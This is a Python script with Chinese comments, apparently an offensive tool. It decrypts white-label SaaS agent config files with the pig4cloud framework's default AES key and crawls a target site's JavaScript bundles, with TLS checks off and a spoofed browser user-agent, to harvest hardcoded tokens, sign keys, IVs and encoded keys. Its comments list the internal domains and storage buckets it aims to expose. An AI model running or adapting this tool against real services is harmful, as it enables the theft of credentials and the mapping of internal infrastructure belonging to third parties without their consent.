#!/usr/bin/env python3
# 白标 SaaS 代理自助台（agent SPA）前端硬编码物穷举 + /cocos/config_data.json 离线解密
# 依赖: pip install pycryptodome requests
# 用法:
#   python3 agent_leak.py decrypt cd.json
#   python3 agent_leak.py chunks https://<agent-host>
import base64, json, re, sys, os

KEY_DEFAULT = b'thanks,pig4cloud'   # pig4cloud 框架默认；bundle 里以 atob("dGhhbmtzLHBpZzRjbG91ZA==") 出现

def decrypt_ecb(body: bytes, key: bytes = KEY_DEFAULT) -> dict:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import unpad
    data = body.strip()
    raw = base64.b64decode(data + b'=' * (-len(data) % 4))
    pt = unpad(AES.new(key, AES.MODE_ECB).decrypt(raw), 16)
    return json.loads(pt)

def decrypt_cbc(body: bytes, key: bytes, iv: bytes) -> dict:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import unpad
    data = body.strip()
    raw = base64.b64decode(data + b'=' * (-len(data) % 4))
    return json.loads(unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(raw), 16))

PATTERNS = {
    'staticToken': rb'staticToken["\']?\s*[:=]\s*["\']([^"\']{8,64})["\']',
    'uuid_token' : rb'["\']([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})["\']',
    'signkey'    : rb'(?:signkey|signKey|getSK)["\']?\s*[:=(]\s*["\']?([^"\',;)]{2,40})',
    'iv16'       : rb'(?:iv|IV)["\']?\s*[:=]\s*["\']([0-9A-Za-z]{16})["\']',
    'atob_key'   : rb'atob\("([A-Za-z0-9+/=]{8,64})"\)',
    'aes_call'   : rb'(AES\.(?:decrypt|encrypt)|MODE_\w+|Pkcs7|ZeroPadding)',
}

def crawl_chunks(base):
    import requests
    s = requests.Session()
    s.trust_env = False          # 不走系统代理
    s.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
    idx = s.get(base.rstrip('/') + '/', timeout=20, verify=False).text
    urls = sorted(set(re.findall(r'["\'](/assets/[A-Za-z0-9._/-]+\.js)["\']', idx)))
    # 入口 chunk 常引用其余 chunk，扫两跳
    seen, hits = set(), []
    for depth in range(2):
        for u in urls:
            if u in seen: continue
            seen.add(u)
            try:
                txt = s.get(base.rstrip('/') + u, timeout=30, verify=False).text
            except Exception as e:
                print('[warn]', u, e); continue
            more = re.findall(r'["\'](/assets/[A-Za-z0-9._/-]+\.js)["\']', txt)
            urls = sorted(set(urls) | set(more))
            found = {}
            for name, pat in PATTERNS.items():
                m = re.findall(pat, txt.encode('utf-8', 'ignore'))
                if m:
                    found[name] = sorted(set(x.decode('utf-8', 'ignore') if isinstance(x, bytes) else x for x in m))[:5]
            if any(k in found for k in ('staticToken', 'signkey', 'iv16', 'atob_key')):
                hits.append((u, found))
                print(f'\n=== {u} ({len(txt)}B) ===')
                for k, v in found.items():
                    print(f'  {k}: {v}')
        print(f'[i] scanned {len(seen)} chunks', file=sys.stderr)
    return hits

if __name__ == '__main__':
    mode = sys.argv[1] if len(sys.argv) > 1 else 'decrypt'
    if mode == 'decrypt':
        cfg = decrypt_ecb(open(sys.argv[2], 'rb').read())
        print(json.dumps(cfg, ensure_ascii=False, indent=2))
        # 关键字段: siteCode / api_domain(可能含 10.x 内网) / agent_domain / oss_domain /
        #           web_bucket_url / commonOssBucket / logReportUrl / tg_domain
    elif mode == 'chunks':
        crawl_chunks(sys.argv[2])
    else:
        print(__doc__)